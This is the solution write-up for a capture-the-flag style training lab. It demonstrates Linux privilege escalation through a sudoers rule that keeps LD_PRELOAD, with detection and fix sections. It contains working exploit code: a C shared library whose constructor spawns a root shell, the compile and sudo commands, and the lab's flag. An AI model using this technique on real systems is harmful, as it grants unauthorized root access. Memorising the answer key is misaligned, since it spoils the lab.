# Lab 09 — Solution

> Spoilers. Try [guide.md](guide.md) first.

## Walkthrough

```bash
# 1. Confirm the config
sudo -l
# Matching Defaults entries: ... env_keep+="LD_PRELOAD"
# (student01) NOPASSWD: /usr/bin/id

# 2. Write a shared library whose constructor spawns a root shell
cat > /tmp/pwn.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor))
void pwn(void) {
    setuid(0);
    setgid(0);
    unsetenv("LD_PRELOAD");       // avoid recursion
    system("/bin/bash");
}
EOF

# 3. Compile it as a shared object
gcc -shared -fPIC -o /tmp/pwn.so /tmp/pwn.c

# 4. Run the allowed command as root WITH your library preloaded
sudo LD_PRELOAD=/tmp/pwn.so /usr/bin/id

# 5. You get a root shell (the constructor ran as root before `id`)
id
cat /opt/lab/09-ld-preload/flag.txt
# RUCR{ld_preload_via_sudo_env}
```

## Why it works

`sudo` runs `/usr/bin/id` as root. Because sudoers keeps `LD_PRELOAD`
(`env_keep`), the root process honors it and the dynamic linker loads
`/tmp/pwn.so` first. Its `constructor` function runs immediately — as root —
launching a shell. `unsetenv("LD_PRELOAD")` stops the preload from re-triggering
inside the new shell.

## Detection

- `auditd` on `execve` shows `id` launched via sudo spawning `/bin/bash`.
- `/var/log/auth.log` records the `sudo` call; a monitoring rule can flag sudo
  invocations where `LD_PRELOAD` is set in the environment.

## Fix

```bash
sudo rm /etc/sudoers.d/91-rucr-ldpreload
```
Keep `Defaults env_reset` and never add `LD_PRELOAD` to `env_keep`.
